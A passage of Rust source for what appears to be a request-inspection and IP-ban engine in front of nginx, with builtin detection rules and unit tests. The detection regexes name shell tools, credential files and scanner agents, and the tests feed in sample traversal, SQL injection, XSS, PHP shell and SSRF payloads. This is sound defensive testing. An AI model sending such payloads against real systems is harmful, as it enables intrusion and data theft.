            "methods-refused",
            "Dangerous HTTP methods",
            "Answers 405 to TRACE, TRACK, DEBUG and CONNECT. No application is served over them and \
             each one is a probe: TRACE echoes the request back (cross-site tracing, and it hands \
             an attacker the cookies HttpOnly was protecting) while DEBUG and TRACK are the old \
             IIS holes. nginx already refuses TRACE on its own, so on a host without inspection \
             this is covered; with inspection on, nginx hands everything to the core and this rule \
             is the one that answers. The method is one of these four, not a single one, and the \
             field takes a list for exactly this case.",
            Conditions {
                method: "TRACE|TRACK|DEBUG|CONNECT".to_string(),
                ..Conditions::default()
            },
            0,
            0,
            Action {
                kind: ActionKind::Status,
                status: 405,
                ..Action::default()
            },
        ),
        rule(
            "4xx-flood",
            "Mixed 4xx flood (simulation)",
            "Sixty answers the client should not be collecting — 400, 401, 403, 404, 405, 429, 444 \
             — within ten minutes from the same IP → 1 h ban, escalating. The rules above catch \
             one status at a time; a scanner that spreads its probing across several families \
             never reaches any of their thresholds. It ships in simulation because an API that \
             answers 401 to an expired token in a poll, or a page whose bundle 404s, looks exactly \
             the same from the log: watch it on real traffic before turning the simulation off.",
            Conditions {
                status: vec![400, 401, 403, 404, 405, 429, 444],
                ..Conditions::default()
            },
            60,
            600,
            Action {
                kind: ActionKind::Ban,
                ttl_s: 3600,
                escalate: vec![3600, 21_600, 86_400],
                max_per_day: 2,
                ..Action::default()
            },
        ),
    ];
    // The ones that need the operator to look at their own traffic before they ban anybody.
    for id in ["write-flood", "scraper-agents", "4xx-flood"] {
        if let Some(rule) = list.iter_mut().find(|rule| rule.id == id) {
            rule.dry_run = true;
        }
    }
    // The scanner example ships in simulation: it is the "look before you enable" lesson.
    if let Some(scanner) = list.iter_mut().find(|rule| rule.id == "scanner-agents") {
        scanner.dry_run = true;
    }
    list
}

/// Factory conditions of a builtin from an earlier revision, oldest last.
///
/// A stored copy that still carries one of them was never edited —the engine has no other way to
/// tell— so it adopts the current ones when the product changes them; a rule someone tuned is left
/// alone. It is a list because an installation can skip a release: the dev instance of this very
/// repository kept a traversal rule from two revisions back and would have kept its stale
/// conditions forever with a single expected value.
fn previous_conditions(id: &str) -> Vec<Conditions> {
    match id {
        "login-bruteforce" => vec![
            Conditions {
                path: r"(?i)(^|/)(login|signin|sign-in|admin|administrator|wp-login\.php|wp-admin|user/login|api/auth/login|api/login)(/|$)".to_string(),
                status: vec![401, 403, 429],
                ..Conditions::default()
            },
            Conditions {
                path: r"(?i)^/(login|signin|sign-in|admin|administrator|wp-login\.php|wp-admin|user/login|api/auth/login|api/login)(/|\?|$)".to_string(),
                status: vec![401, 403, 429],
                ..Conditions::default()
            },
        ],
        "exploits-paths" => vec![
            Conditions {
                path: r"(?i)(^|/)\.(git|svn|hg|env|ds_store|htaccess|htpasswd|npmrc|aws)(/|$)|(^|/)(wp-config\.php|configuration\.php|settings\.py|backup\.(sql|zip|tar\.gz)|dump\.sql|database\.sql)$|(^|/)(phpmyadmin|pma|myadmin|adminer|dbadmin)(/|$)".to_string(),
                ..Conditions::default()
            },
            // The first one, anchored to the root of the site.
            Conditions {
                path: r"(?i)(^|/)\.(git|svn|hg|env|ds_store|htaccess|htpasswd|npmrc|aws)(/|$)|/(wp-config\.php|configuration\.php|settings\.py|backup\.(sql|zip|tar\.gz)|dump\.sql|database\.sql)$|^(/phpmyadmin|/pma|/myadmin|/adminer|/dbadmin)(/|$)".to_string(),
                ..Conditions::default()
            },
        ],
        "exploits-sqli" => vec![Conditions {
            query: r"(?i)(union.*select.*\(|union.*all.*select.*|concat.*\()".to_string(),
            ..Conditions::default()
        }],
        "exploits-injection" => vec![Conditions {
            query: r"(?i)(<|%3c).*script.*(>|%3e)|GLOBALS(=|\[|%3d)|_REQUEST(=|\[|%3d)|proc/self/environ|mosConfig_|base64_(en|de)code\(".to_string(),
            ..Conditions::default()
        }],
        "exploits-traversal" => vec![
            Conditions {
                path: r"(?i)(^|/)(\.\./|%2e%2e/|\.\.%2f)".to_string(),
                query: r"(?i)[a-z0-9_]+=(http://|http%3a%2f%2f|(\.\.//?)+|/([a-z0-9_.]//?)+)".to_string(),
                ..Conditions::default()
            },
            // Before the encoded `http%3a%2f%2f` was added to the query half.
            Conditions {
                path: r"(?i)(^|/)(\.\./|%2e%2e/|\.\.%2f)".to_string(),
                query: r"(?i)[a-z0-9_]+=(http://|(\.\.//?)+|/([a-z0-9_.]//?)+)".to_string(),
                ..Conditions::default()
            },
        ],
        "exploits-shell" => vec![Conditions {
            query: r"(?i)(php://(input|filter|stdin)|expect://|data:text/html|;\s*(cat|id|whoami|uname|curl|wget|nc|bash|sh)\b|\|\s*(ba|z)?sh\b|\$\(|`[^`]+`|/etc/(passwd|shadow)|/proc/self/environ|\$\{jndi:|allow_url_(include|fopen)=|auto_prepend_file=)".to_string(),
            ..Conditions::default()
        }],
        "scanner-agents" => vec![Conditions {
            agent: r"(?i)(nikto|nuclei|sqlmap|masscan|zgrab|gobuster|feroxbuster|dirbuster|dirb|nmap|acunetix|nessus|openvas|wpscan|hydra|whatweb)".to_string(),
            ..Conditions::default()
        }],
        "bad-request-storm" => vec![Conditions {
            status: vec![400],
            ..Conditions::default()
        }],
        _ => Vec::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A ban that names an address. Every ban does now; the helper keeps the tests readable.
    fn ip_ban(placed: Option<Ban>, what: &str) -> Ban {
        placed.unwrap_or_else(|| panic!("{what}: nothing was banned"))
    }

    fn temp_store() -> (RuleStore, tempfile::TempDir) {
        let dir = tempfile::tempdir().expect("temporary");
        let store = RuleStore::load(
            &dir.path().join("rules.json"),
            &dir.path().join("bans.json"),
        );
        store.ensure_host("web");
        (store, dir)
    }

    fn info<'a>(path: &'a str, query: &'a str, ip: &'a str) -> RequestInfo<'a> {
        RequestInfo {
            host_id: "web",
            method: "GET",
            path,
            query,
            client_ip: ip,
            user_agent: "curl/8",
            profile: "",
            asn: None,
            asn_class: "",
        }
    }

    #[test]
    fn seeds_the_builtin_rules() {
        let (store, _dir) = temp_store();
        let rules = store.list();
        let ids: Vec<&str> = rules.iter().map(|rule| rule.id.as_str()).collect();
        assert!(ids.contains(&"exploits-paths"));
        assert!(ids.contains(&"login-bruteforce"));
        assert!(ids.contains(&"scanner-404-storm"));
        assert!(rules.iter().all(|rule| rule.builtin));
    }

    // ─── Request decoding, method lists and hardening builtins ───

    fn request_with_method<'a>(method: &'a str, path: &'a str) -> RequestInfo<'a> {
        RequestInfo {
            method,
            ..request(path, "", "")
        }
    }

    #[test]
    fn a_payload_encoded_twice_is_read_after_the_engine_decodes_it_once() {
        // nginx hands the core the request line as the client wrote it. Encoded twice,
        // `%252e%252e` carries no `%2e%2e`, so a traversal pattern written the obvious way never
        // sees it — while the app it aims at decodes it and reads `../`. The engine decodes one
        // level before matching, which is the level that gives the payload its known shape.
        assert!(builtin_matches(
            "exploits-traversal",
            &request("/%252e%252e/%252e%252e/etc/passwd", "", "")
        ));
        assert!(builtin_matches(
            "exploits-traversal",
            &request("/%2e%2e/etc/passwd", "", "")
        ));
        // One level also hides a dotfile from a pattern written with the dot in it.
        assert!(builtin_matches(
            "exploits-paths",
            &request("/%2eenv", "", "")
        ));
        assert!(builtin_matches(
            "exploits-paths",
            &request("/blog/%2egit/config", "", "")
        ));
        // …and leaves ordinary traffic exactly where it was.
        assert!(!builtin_matches(
            "exploits-traversal",
            &request("/blog/2026/mi-entrada", "", "")
        ));
        assert!(!builtin_matches(
            "exploits-paths",
            &request("/api/v1/hosts", "", "")
        ));
        assert!(!builtin_matches(
            "exploits-paths",
            &request("/docs/ssh.html", "", "")
        ));
    }

    #[test]
    fn a_method_list_matches_each_of_its_tokens_and_nothing_else() {
        for method in ["TRACE", "TRACK", "DEBUG", "CONNECT", "trace"] {
            assert!(
                builtin_matches("methods-refused", &request_with_method(method, "/")),
                "{method}"
            );
        }
        for method in ["GET", "POST", "HEAD", "OPTIONS", "PUT", "TRACEY"] {
            assert!(
                !builtin_matches("methods-refused", &request_with_method(method, "/")),
                "{method}"
            );
        }
    }

    #[test]
    fn the_new_builtins_ship_as_designed() {
        let rules = builtin_rules();
        let refused = rules
            .iter()
            .find(|rule| rule.id == "methods-refused")
            .expect("methods-refused");
        assert_eq!(refused.action.kind, ActionKind::Status);
        assert_eq!(refused.action.status, 405);
        let flood = rules
            .iter()
            .find(|rule| rule.id == "4xx-flood")
            .expect("4xx-flood");
        assert!(flood.dry_run, "it looks at real traffic before it bans");
        assert_eq!(flood.threshold, 60);
        assert!(flood.when.status.contains(&405));
    }

    #[test]
    fn the_traversal_rule_and_its_query_half_are_two_rules_now() {
        // One rule carried both conditions, and this engine ANDs them: a request had to have `../`
        // in the path *and* a URL in the query before either half fired, so `?file=../../etc/passwd`
        // — the ordinary way in — went through untouched. They are two rules now.
        assert!(builtin_matches(
            "exploits-traversal",
            &request("/%2e%2e/etc/passwd", "", "")
        ));
        assert!(!builtin_matches(
            "exploits-traversal",
            &request("/index.php", "file=../../etc/passwd", "")
        ));
        assert!(builtin_matches(
            "exploits-ssrf",
            &request("/index.php", "file=../../etc/passwd", "")
        ));
        assert!(builtin_matches(
            "exploits-ssrf",
            &request("/fetch", "url=http%3a%2f%2f169.254.169.254%2flatest", "")
        ));
        assert!(builtin_matches(
            "exploits-ssrf",
            &request("/login", "next=http://evil.example/x", "")
        ));
        // A redirect to a path of this site is what every login form does.
        assert!(!builtin_matches(
            "exploits-ssrf",
            &request("/login", "next=/admin/users", "")
        ));
        assert!(!builtin_matches(
            "exploits-ssrf",
            &request("/search", "q=docker+compose", "")
        ));
    }

    #[test]
    fn the_endpoints_only_a_scanner_asks_for_are_closed() {
        for path in [
            "/@fs/etc/passwd",
            "/boaform/admin/formLogin",
            "/hnap1",
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/actuator/heapdump",
            "/.ssh/id_rsa",
            "/pearcmd.php",
            "/blog/pearcmd.php",
        ] {
            assert!(
                builtin_matches("exploits-paths", &request(path, "", "")),
                "{path}"
            );
        }
        // The pattern must not close an ordinary page that happens to share a name.
        for path in [
            "/pearcmd-notes",
            "/api/actuator",
            "/static/@font-face.woff2",
            "/vendor/phpunit/README.md",
        ] {
            assert!(
                !builtin_matches("exploits-paths", &request(path, "", "")),
                "{path}"
            );
        }
    }

    #[test]
    fn the_blind_injection_and_the_shell_helpers_are_covered() {
        assert!(builtin_matches(
            "exploits-sqli",
            &request("/item", "id=1+AND+sleep(5)", "")
        ));
        assert!(builtin_matches(
            "exploits-sqli",
            &request("/item", "id=1+AND+benchmark(1000000,md5(1))", "")
        ));
        assert!(builtin_matches(
            "exploits-sqli",
            &request(
                "/item",
                "id=(select+table_name+from+information_schema.tables)",
                ""
            )
        ));
        assert!(builtin_matches(
            "exploits-injection",
            &request("/p", "next=javascript:alert(1)", "")
        ));
        assert!(builtin_matches(
            "exploits-injection",
            &request("/p", "q=<img+onerror=alert(1)>", "")
        ));
        assert!(builtin_matches(
            "exploits-injection",
            &request("/p", "q=<?php+system($_GET[1]);?>", "")
        ));
        assert!(builtin_matches(
            "exploits-shell",
            &request("/p", "x=auto_append_file=/etc/passwd", "")
        ));
        assert!(builtin_matches(
            "exploits-shell",
            &request("/p", "x=1&%ADd+allow_url_include%3d1", "")
        ));
        // Keyword-only patterns would flag ordinary searches: a search box is not an injection.
        for query in [
            "q=update&page=2",
            "q=select+all+products",
            "q=drop+the+bass&genre=jazz",
            "q=delete&id=7",
            "q=a;b;c",
        ] {
            assert!(
                !builtin_matches("exploits-sqli", &request("/search", query, "")),
                "sqli {query}"
            );
            assert!(
                !builtin_matches("exploits-shell", &request("/search", query, "")),
                "shell {query}"
            );
        }
    }

    #[test]
    fn the_traversal_rule_adopts_its_split_conditions() {
        let dir = tempfile::tempdir().expect("temporary");
        let rules_path = dir.path().join("rules.json");
        let bans_path = dir.path().join("bans.json");
        // The file the previous revision left behind: both conditions on one rule.
        let mut rules = builtin_rules();
        let mut traversal = rules.remove(
            rules
                .iter()
                .position(|rule| rule.id == "exploits-traversal")
                .expect("traversal"),
        );
        traversal.when = previous_conditions("exploits-traversal")
            .pop()
            .expect("legacy");
        rules.push(traversal);
        let file = json!({ "rules": rules, "bindings": {} });
        std::fs::write(&rules_path, serde_json::to_vec(&file).expect("json")).expect("write");

        let store = RuleStore::load(&rules_path, &bans_path);
        let stored = store.get("exploits-traversal").expect("rule");
        assert!(
            stored.when.query.is_empty(),
            "the query half moved to its own rule"
        );
        let factory = builtin_rules()
            .into_iter()
            .find(|rule| rule.id == "exploits-traversal")
            .expect("factory");
        assert_eq!(stored.when, factory.when);
        assert!(
            store.get("exploits-ssrf").is_some(),
            "and the new rule is there"
        );
    }

    #[test]
    fn blocks_git_and_env_without_touching_upstream() {
        let (store, _dir) = temp_store();
        let decision = store.check_request(&info("/.git/config", "", "203.0.113.7"));
        assert_eq!(decision.status(), Some(404));
        assert_eq!(decision.rule_id(), Some("exploits-paths"));

        let clean = store.check_request(&info("/index.html", "", "203.0.113.7"));
        assert_eq!(clean, Decision::Pass);
    }

    #[test]
    fn blocks_sql_injection_in_query() {
        let (store, _dir) = temp_store();
        let decision = store.check_request(&info(
            "/productos",
            "id=1'%20union%20select%20(password)%20from%20users",
            "203.0.113.7",
        ));
        assert_eq!(decision.status(), Some(403));
    }

    #[test]
    fn three_login_failures_in_half_an_hour_ban() {
        let (store, _dir) = temp_store();
        let req = RequestInfo {
            host_id: "web",
            method: "POST",
            path: "/login",
            query: "",
            client_ip: "203.0.113.9",
            user_agent: "Mozilla/5.0",
            profile: "",
            asn: None,
            asn_class: "",
        };
        assert!(store.observe_response(&req, 401).is_none());
        assert!(store.observe_response(&req, 401).is_none());
        let ban = ip_ban(
            store.observe_response(&req, 401),
            "ban on the third failure",
        );
        assert_eq!(ban.rule_id, "login-bruteforce");
        assert_eq!(ban.strikes, 1);
        // 1 h ban, and the fourth attempt never even reaches the engine.
        assert!(ban.until_ms - ban.created_at_ms >= 3_600_000);
        assert!(store.is_banned("203.0.113.9").is_some());
    }

    #[test]
    fn a_storm_of_404s_bans_the_scanner() {
        let (store, _dir) = temp_store();
        // A neutral path: one that probes for secrets is banned by its own rule much sooner.
        let scan = info("/blog/entrada-que-no-existe", "", "203.0.113.60");
        for hit in 1..20 {
            assert!(
                store.observe_response(&scan, 404).is_none(),
                "ban too early at {hit}"
            );
        }
        let ban = ip_ban(
            store.observe_response(&scan, 404),
            "ban on the twentieth 404",
        );
        assert_eq!(ban.rule_id, "scanner-404-storm");
        assert_eq!(ban.evidence[0].path, "/blog/entrada-que-no-existe");

        // Only a 404 counts, and the private allowlist is never banned.
        let ok = info("/", "", "203.0.113.61");
        for _ in 0..30 {
            assert!(store.observe_response(&ok, 200).is_none());
        }
        let lan = info("/no-existe", "", "10.0.0.9");
        for _ in 0..30 {
            assert!(store.observe_response(&lan, 404).is_none());
        }
        assert!(store.is_banned("10.0.0.9").is_none());
    }

    #[test]
    fn the_log_counts_the_status_rules_of_an_inspected_host() {
        let (store, _dir) = temp_store();
        let req = RequestInfo {
            host_id: "web",
            method: "POST",
            path: "/login",
            query: "",
            client_ip: "203.0.113.62",
            user_agent: "Mozilla/5.0",
            profile: "",
            asn: None,
            asn_class: "",
        };
        // The response crossed the core and nginx logged it: the log is still the one source,
        // and the only place where nginx's own 401 (basic auth) would appear.
        assert!(store.observe_log(&req, 401, true, false).is_none());
        assert!(store.observe_log(&req, 401, true, false).is_none());
        let ban = ip_ban(
            store.observe_log(&req, 401, true, false),
            "ban on the third failure",
        );
        assert_eq!(ban.rule_id, "login-bruteforce");
    }

    #[test]
    fn a_challenge_is_placed_from_the_log_and_names_the_visitor() {
        let (store, _dir) = temp_store();
        store.set_ban_policy(
            "web",
            vec![BanStep::Challenge, BanStep::Challenge, BanStep::Ip],
            true,
        );
        ban_rule(&store);
        let id = "6f1d3c4b5a69788796a5b4c3d2e1f009";
        let req = RequestInfo {
            host_id: "web",
            method: "POST",
            path: "/login",
            query: "",
            client_ip: "203.0.113.66",
            user_agent: "Mozilla/5.0",
            profile: id,
            asn: None,
            asn_class: "",
        };
        // The cookie is in the log line now, so the honest host does not need the core in the
        // path: the challenge follows the visitor and never the shared address.
        assert!(store.observe_log(&req, 401, false, false).is_none());
        assert!(store.observe_log(&req, 401, false, false).is_none());
        assert!(store.visitor_challenged(id).is_some());
        assert!(store.is_challenged("203.0.113.66").is_none());
        assert!(store.is_banned("203.0.113.66").is_none());

        // A line without a cookie cannot name anyone: the address is challenged, not banned.
        let anonymous = RequestInfo {
            profile: "",
            client_ip: "203.0.113.67",
            ..req
        };
        assert!(store.observe_log(&anonymous, 401, false, false).is_none());
        assert!(store.observe_log(&anonymous, 401, false, false).is_none());
        assert!(store.is_banned("203.0.113.67").is_none());
        assert!(store.is_challenged("203.0.113.67").is_some());
    }

    #[test]
    fn the_log_bans_from_the_request_only_without_inspection() {
        let (store, _dir) = temp_store();
        // The scanner example ships in simulation; here it has to act.
        store
            .update(
                "scanner-agents",
                RulePatch {
                    dry_run: Some(false),
                    ..RulePatch::default()
                },
            )
            .expect("simulation off");
        let bot = RequestInfo {
            host_id: "web",
            method: "GET",
            path: "/",
            query: "",
            client_ip: "203.0.113.63",
            user_agent: "nikto/2.5",
            profile: "",
            asn: None,
            asn_class: "",
        };
        // On an inspected host the request already went through `check_request`: counting it
        // here as well would double every hit.
        assert!(store.observe_log(&bot, 200, true, false).is_none());
        assert!(store.is_banned("203.0.113.63").is_none());
        let ban = ip_ban(
            store.observe_log(&bot, 200, false, false),
            "ban from the log",
        );
        assert_eq!(ban.rule_id, "scanner-agents");

        // A rule that has to answer needs the core in the path: the log cannot close a door
        // that was already opened.
        let closet = info("/.git/config", "", "203.0.113.64");
        assert!(store.observe_log(&closet, 404, false, false).is_none());
        assert!(store.is_banned("203.0.113.64").is_none());
    }

    #[test]
    fn the_login_rule_matches_the_path_at_any_depth() {
        let (store, _dir) = temp_store();
        for (index, path) in [
            "/loquesea/login",
            "/mi-app/api/login",
            "/blog/wp-login.php",
            "/login",
        ]
        .iter()
        .enumerate()
        {
            let ip = format!("203.0.113.7{index}");
            let req = info(path, "", &ip);
            for _ in 0..2 {
                assert!(
                    store.observe_log(&req, 401, false, false).is_none(),
                    "{path}"
                );
            }
            let ban = ip_ban(
                store.observe_log(&req, 401, false, false),
                "a path that looks like a login bans",
            );
            assert_eq!(ban.rule_id, "login-bruteforce");
        }

        // Whole segments only: a page that merely starts with the word is not a login.
        for path in ["/login-help", "/blog/administracion", "/api/lista"] {
            let req = info(path, "", "203.0.113.80");
            for _ in 0..5 {
                assert!(store.observe_log(&req, 401, false, false).is_none());
            }
        }
        assert!(store.is_banned("203.0.113.80").is_none());
    }

    #[test]
    fn access_list_failures_count_for_the_login_rule_on_any_path() {
        let (store, _dir) = temp_store();
        let req = info("/", "", "203.0.113.81");
        // A 401 from nginx's basic auth on the root: the login rule sees it with the flag.
        for _ in 0..2 {
            assert!(store.observe_log(&req, 401, false, true).is_none());
        }
        let ban = ip_ban(
            store.observe_log(&req, 401, false, true),
            "the third access list failure bans",
        );
        assert_eq!(ban.rule_id, "login-bruteforce");
        // Without the flag the same root 401 is not a login path.
        let other = info("/", "", "203.0.113.82");
        for _ in 0..5 {
            assert!(store.observe_log(&other, 401, false, false).is_none());
        }
    }

    #[test]
    fn a_builtin_with_the_old_conditions_adopts_the_new_ones() {
        let dir = tempfile::tempdir().expect("temporary");
        let rules_path = dir.path().join("rules.json");
        let bans_path = dir.path().join("bans.json");
        // The file an older version left behind: the factory login regex, before it matched at
        // any depth, and the product text of that revision.
        let mut rules = builtin_rules();
        let mut login = rules.remove(
            rules
                .iter()
                .position(|rule| rule.id == "login-bruteforce")
                .expect("login"),
        );
        login.when = previous_conditions("login-bruteforce")
            .pop()
            .expect("legacy");
        login.name = "Login brute force (old)".to_string();
        login.builtin_rev = 2;
        rules.push(login);
        let file = json!({ "rules": rules, "bindings": {} });
        std::fs::write(&rules_path, serde_json::to_vec(&file).expect("json")).expect("write");

        let store = RuleStore::load(&rules_path, &bans_path);
        let current = store.get("login-bruteforce").expect("rule");
        let factory = builtin_rules()
            .into_iter()
            .find(|rule| rule.id == "login-bruteforce")
            .expect("factory");
        assert_eq!(current.when, factory.when, "the conditions are upgraded");
        assert_eq!(current.name, factory.name, "and the text with them");

        // One somebody tuned keeps its own conditions.
        let path = dir.path().join("tuned.json");
        std::fs::write(
            &path,
            serde_json::to_vec(&json!({ "rules": [{
                "id": "login-bruteforce",
                "name": "Mi login",
                "description": "",
                "enabled": true,
                "dry_run": false,
                "builtin": true,
                "builtin_rev": 2,
                "host_id": "",
                "when": { "path": "^/mio/login$", "status": [401] },
                "threshold": 2,
                "window_s": 60,
                "action": { "kind": "ban", "ttl_s": 600, "escalate": [], "max_per_day": 0 },
            }], "bindings": {} }))
            .expect("json"),
        )
        .expect("write");
        let tuned = RuleStore::load(&path, &bans_path)
            .get("login-bruteforce")
            .expect("tuned");
        assert_eq!(tuned.when.path, "^/mio/login$");
        assert_eq!(tuned.when.status, vec![401]);
        assert_eq!(tuned.threshold, 2);
    }

    #[test]
    fn the_simulation_never_offers_an_ip_the_allowlist_protects() {
        let (store, _dir) = temp_store();
        let samples: Vec<RequestSample> = ["127.0.0.1", "192.168.1.9", "203.0.113.20"]
            .iter()
            .flat_map(|ip| [ip, ip, ip])
            .map(|ip| RequestSample {
                host_id: "web".to_string(),
                method: "POST".to_string(),
                path: "/login".to_string(),
                client_ip: ip.to_string(),
                status: Some(401),
                at_ms: 1_000,
                ..RequestSample::default()
            })
            .collect();
        let result = store
            .simulate("login-bruteforce", &samples)
            .expect("simulate");
        let offenders = result["offenders"].as_array().expect("offenders");
        assert_eq!(offenders.len(), 1);
        assert_eq!(offenders[0]["ip"], "203.0.113.20");
    }

    #[test]
    fn the_ban_escalates_with_recurrence() {
        let (store, _dir) = temp_store();
        let req = RequestInfo {
            host_id: "web",
            method: "POST",
            path: "/login",
            query: "",
            client_ip: "203.0.113.10",
            user_agent: "Mozilla/5.0",
            profile: "",
            asn: None,
            asn_class: "",
        };
        for expected_ttl in [3_600_000u64, 21_600_000, 86_400_000, 604_800_000] {
            for _ in 0..3 {
                store.observe_response(&req, 401);
            }
            if let Some(ban) = store.is_banned("203.0.113.10") {
                // The ban from the previous round is replaced by the new one
                assert!(ban.until_ms - ban.created_at_ms >= expected_ttl);
            }
            store.unban("203.0.113.10");
        }
    }

    /// What the hosts list shows about a host's rules: only what is switched on in both places,
    /// and the flags the badges use.
    #[test]
    fn the_host_summary_counts_only_what_is_switched_on() {
        let (store, _dir) = temp_store();
        let ban = ban_rule(&store);
        let block = store
            .create(
                serde_json::from_value::<Rule>(json!({
                    "name": "cierra /admin",
                    "when": { "path": "^/admin" },
                    "action": { "kind": "block" }
                }))
                .expect("rule from json"),
            )
            .expect("created");
        let binding = |rule_id: &str, enabled: bool, dry_run: Option<bool>| Binding {
            rule_id: rule_id.to_string(),
            enabled,
            dry_run,
            action: None,
        };
        // `temp_store` already bound the builtin set to `web`, so this uses a host of its own.
        let host = "sin-reglas";
        assert_eq!(
            store.host_summary(host).active,
            0,
            "a host with no bindings"
        );
        store
            .upsert_binding(host, binding(&ban.id, true, None))
            .expect("binding");
        store
            .upsert_binding(host, binding(&block.id, false, None))
            .expect("binding");

        let summary = store.host_summary(host);
        assert_eq!(summary.active, 1, "the switched-off rule does not count");
        assert_eq!(summary.ban, 1, "an active ban rule");
        assert_eq!(summary.dry_run, 0);
        assert_eq!(
            summary.needs_inspection, 0,
            "a ban runs from the log, whatever the host ladder does"
        );

        // Switched on and measuring: both counters follow the host's override.
        store
            .upsert_binding(host, binding(&block.id, true, Some(true)))
            .expect("binding");
        let summary = store.host_summary(host);
        assert_eq!(summary.active, 2);
        assert_eq!(summary.dry_run, 1);
        assert_eq!(summary.needs_inspection, 1, "Block cuts the request");
    }

    /// A ban rule for the host `web`; what the ban *does* comes from the host's ladder.
    fn ban_rule(store: &RuleStore) -> Rule {
        store
            .create(
                serde_json::from_value::<Rule>(json!({
                    "name": "login brute force",
                    "host_id": "web",
                    "when": { "path": "^/login$" },
                    "threshold": 2,
                    "window_s": 600,
                    "action": {
                        "kind": "ban",
                        "ttl_s": 3600,
                        "escalate": [3600],
                        "max_per_day": 10
                    }
                }))
                .expect("rule from json"),
            )
            .expect("created")
    }

    #[test]
    fn a_visitor_challenge_spares_the_address_and_its_neighbours() {
        let (store, _dir) = temp_store();
        store.set_ban_policy(
            "web",
            vec![BanStep::Challenge, BanStep::Challenge, BanStep::Ip],
            true,
        );
        let rule = ban_rule(&store);
        assert!(
            !rule.action.needs_inspection(),
            "a ban runs from the log like any other"
        );
        let id = "0123456789abcdef0123456789abcdef";

        let first = RequestInfo {
            profile: id,
            ..info("/login", "", "203.0.113.90")
        };
        assert_eq!(store.check_request(&first), Decision::Pass);
        let second = RequestInfo {
            profile: id,
            ..info("/login", "", "203.0.113.90")
        };
        assert_eq!(store.check_request(&second), Decision::Pass);
        assert!(store.visitor_challenged(id).is_some());
        assert!(
            store.is_challenged("203.0.113.90").is_none(),
            "the address is innocent"
        );
        assert!(store.is_banned("203.0.113.90").is_none());

        // A different browser from the same address: its own cookie, its own counter, and it is
        // not on a challenge because of what another visitor did.
        let neighbour = "ffffffffffffffffffffffffffffffff";
        let other = RequestInfo {
            profile: neighbour,
            ..info("/login", "", "203.0.113.90")
        };
        assert_eq!(store.check_request(&other), Decision::Pass);
        assert!(store.challenge_for("203.0.113.90", neighbour).is_none());
        assert!(store.is_banned("203.0.113.90").is_none());
    }

    #[test]
    fn the_address_scope_still_bans_the_address() {
        let (store, _dir) = temp_store();
        ban_rule(&store);
        let id = "0123456789abcdef0123456789abcdef";
        let req = RequestInfo {
            profile: id,
            ..info("/login", "", "203.0.113.92")
        };
        assert_eq!(store.check_request(&req), Decision::Pass);
        assert!(matches!(
            store.check_request(&req),
            Decision::Respond { status: 403, .. }
        ));
        assert!(store.is_banned("203.0.113.92").is_some());
        assert!(store.visitor_challenged(id).is_none());
    }

    #[test]
    fn the_host_ladder_walks_challenge_then_address() {
        let (store, _dir) = temp_store();
        store.set_ban_policy(
            "web",
            vec![BanStep::Challenge, BanStep::Challenge, BanStep::Ip],
            true,
        );
        ban_rule(&store);
        let id = "0123456789abcdef0123456789abcdef";
        let req = RequestInfo {
            profile: id,
            ..info("/login", "", "203.0.113.94")
        };

        // First offence: the visitor is challenged, and nobody is banned.
        assert_eq!(store.check_request(&req), Decision::Pass);
        assert_eq!(store.check_request(&req), Decision::Pass);
        assert!(store.visitor_challenged(id).is_some());
        assert!(store.is_challenged("203.0.113.94").is_none());
        assert!(store.is_banned("203.0.113.94").is_none());

        // Second offence: another challenge, still no address cut.
        assert_eq!(store.check_request(&req), Decision::Pass);
        assert_eq!(store.check_request(&req), Decision::Pass);
        assert!(store.is_banned("203.0.113.94").is_none());

        // Third offence (after the visitor challenge is lifted): the address is cut.
        assert!(store.lift_challenge(id));
        assert_eq!(store.check_request(&req), Decision::Pass);
        assert!(matches!(
            store.check_request(&req),
            Decision::Respond { status: 403, .. }
        ));
        let ban = store
            .is_banned("203.0.113.94")
            .expect("the address is banned");
        assert_eq!(ban.strikes, 3);
    }

    #[test]
    fn a_challenge_only_ladder_never_bans_anyone() {
        let (store, _dir) = temp_store();
        store.set_ban_policy(
            "web",
            vec![BanStep::Challenge, BanStep::Challenge, BanStep::Challenge],
            true,
        );
        ban_rule(&store);
        let req = info("/login", "", "203.0.113.95");
        for _ in 0..10 {
            assert_eq!(store.check_request(&req), Decision::Pass);
        }
        assert!(store.is_challenged("203.0.113.95").is_some());
        assert!(store.is_banned("203.0.113.95").is_none());
        assert!(store.challenged_vids().is_empty());
    }

    #[test]
    fn a_challenge_step_on_a_host_with_no_challenge_bans_the_address() {
        let (store, _dir) = temp_store();
        store.set_ban_policy(
            "web",
            vec![BanStep::Challenge, BanStep::Challenge, BanStep::Challenge],
            false,
        );
        ban_rule(&store);
        let req = info("/login", "", "203.0.113.96");
        assert_eq!(store.check_request(&req), Decision::Pass);
        assert!(matches!(
            store.check_request(&req),
            Decision::Respond { status: 403, .. }
        ));
        assert!(store.is_banned("203.0.113.96").is_some());
        assert!(store.is_challenged("203.0.113.96").is_none());
    }

    #[test]
    fn lifting_a_visitor_challenge_frees_only_that_visitor() {
        let (store, _dir) = temp_store();
        store.set_ban_policy(
            "web",
            vec![BanStep::Challenge, BanStep::Challenge, BanStep::Challenge],
            true,
        );
        ban_rule(&store);
        let id = "0123456789abcdef0123456789abcdef";
        let req = RequestInfo {
            profile: id,
            ..info("/login", "", "203.0.113.93")
        };
        store.check_request(&req);
        store.check_request(&req);
        assert!(store.visitor_challenged(id).is_some());
        assert_eq!(store.challenged_vids(), vec![id.to_string()]);
        assert!(store.lift_challenge(id));
        assert!(store.visitor_challenged(id).is_none());
        assert!(store.challenged_vids().is_empty());
        assert!(!store.lift_challenge(id), "the second lift finds nothing");
    }

    #[test]
    fn an_automatic_ban_survives_a_restart() {
        // It used to live only in memory: `bans.json` is the truth about what is blocked.
        let (store, dir) = temp_store();
        store.observe_response(&info("/.env", "", "198.51.100.40"), 404);
        store.observe_response(&info("/.env", "", "198.51.100.40"), 404);
        store.observe_response(&info("/.env", "", "198.51.100.40"), 404);
        assert!(store.is_banned("198.51.100.40").is_some());
        let reloaded = RuleStore::load(
            &dir.path().join("rules.json"),
            &dir.path().join("bans.json"),
        );
        assert!(reloaded.is_banned("198.51.100.40").is_some());
    }

    #[test]
    fn private_allowlist_is_never_banned() {
        let (store, _dir) = temp_store();
        for _ in 0..10 {
            assert!(
                store
                    .observe_response(&info("/login", "", "192.168.1.20"), 401)
                    .is_none()
            );
        }
        assert!(store.is_banned("192.168.1.20").is_none());
